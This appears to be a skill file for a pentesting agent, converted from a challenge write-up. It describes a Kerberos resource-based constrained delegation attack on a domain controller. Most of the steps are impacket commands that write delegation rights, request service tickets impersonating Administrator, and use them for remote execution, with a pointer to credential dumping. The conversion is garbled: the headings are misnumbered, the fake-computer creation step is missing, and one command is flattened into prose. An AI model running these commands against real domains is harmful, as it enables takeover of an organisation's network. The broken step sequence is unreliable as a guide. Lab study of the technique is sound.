---
id: challenge-resource-based-constrained-delegation-attack-139431
name: resource based constrained delegation attack
description: Reference: https://github.com/tothi/rbcd-attack#abusing-kerberos-resource-based-constrained-delegation
category: pwn
triggers: [resource based constrained delegation attack, general, unknown, resource, based, constrained, delegation, attack]
tools: [file]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-bbd60b193b62
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [impacket]
---
# resource based constrained delegation attack

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-bbd60b193b62.json` (`TECH-74B3F6ED8F64C00A`)
**Source validation:** `imported`

## When to use

- resource based constrained delegation attack
- general
- Unknown

## Steps

### 1. 2. Modify Delegation Rights

We can use rbcd.py for abusing msDS-AllowedToActOnBehalfOfOtherIdentity property of the target.

```bash
impacket-rbcd -delegate-from 'FAKECOMPUTER$' -delegate-to 'DC$' -dc-ip {target_ip} -action 'write' 'example.local/username:password'
```

### 2. 3. Get the Impersonated Service Ticket

Impersonated service tickets may allow high-level access to services on the target like CIFS (Common Internet File System), HTTPs, etc.

```bash
impacket-getST -spn 'cifs/dc.example.local' -impersonate Administrator -dc-ip {target_ip} 'example.local/FAKECOMPUTER$:password123'
# or
impacket-getST -spn 'ldap/dc.example.local' -impersonate Administrator -dc-ip {target_ip} 'example.local/FAKECOMPUTER$:password123'
```

### 3. 4. Use the Service Ticket

After getting the service ticket, we can use it for further pentesting. Before doing that, we need to add the environment variable as below: Login to Services with Kerberos Auth k: Use Kerberos Auth no-pass: No password impacket-wmiexec example.local/Administrator@example.local -k -no-pass Dump credentials See Dumping Windows Password Hashes

```bash
export KRB5CCNAME=`pwd`/admin.ccache

# Check by listing tickets.
# If the klist command not found, install it by `apt install krb5-user`
klist
```

## Placeholders to review

`FAKECOMPUTER`, `KRB5CCNAME`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
